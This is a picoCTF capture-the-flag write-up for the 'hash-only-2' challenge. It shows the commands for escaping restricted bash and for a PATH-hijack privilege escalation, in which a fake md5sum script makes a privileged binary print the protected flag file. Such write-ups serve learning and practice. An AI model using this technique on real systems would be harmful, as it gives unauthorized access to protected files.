---
title: "hash-only-2"
date: 2026-12-13
platform: "picoCTF"
category: "rev"
difficulty: "Medium"
points: 50
arch: "x86-64"
format: "ELF"
time: "30 min"
minutes: 30
tags: ["privesc", "PATH hijack", "rbash escape"]
class: ["Strings & patching"]
---
this challenge is a sequal to hash-only-1, so it follows the same format

when I loaded into the ssh, I tried `ls -la` but nothing came up, matter of fact the entire directory I am in is empty

![screenshot](/img/crackmes/hash-only-2/fe098708bea0d5b9e5a78c8a67880c49.png)

so, let's try to find the flaghasher file,

`find / -type f -name "flaghasher"`

ok so no matter how I ran it, I could not get it to find the flaghasher file, so I realized I need to get out of `rbash` (restricted bash) which I found out I was put in from the start of the challenge since I couldn't even use `cd`

I just tried `bash` and it gave me a normal shell, awesome. (You can also use dash but it messes with how the terminal looks - still will give you a normal terminal instead of a restricted one)

finally found the flaghasher: it is in `/usr/local/bin/flaghasher`:
![screenshot](/img/crackmes/hash-only-2/8c7d443f53c449d77d1f4607c65fca11.png)

ok so after running it, it still does the same stuff:
![screenshot](/img/crackmes/hash-only-2/d5fd87048cfa6b323ac3cfd2982483be.png)

since it does not look much different, let's just try the exploit we tried in hash-only-1, which is:
1. `echo -e '#!/bin/bash\ncat "$@"\n/bin/md5sum "$@"' > md5sum`
2. `chmod +x md5sum`
3. `PATH=.:$PATH ./flaghasher`
4. get the flag

here is the entire process again (which worked suprisingly):
![screenshot](/img/crackmes/hash-only-2/db0e4506e9743d2dfbfa782eb09fc0e7.png)
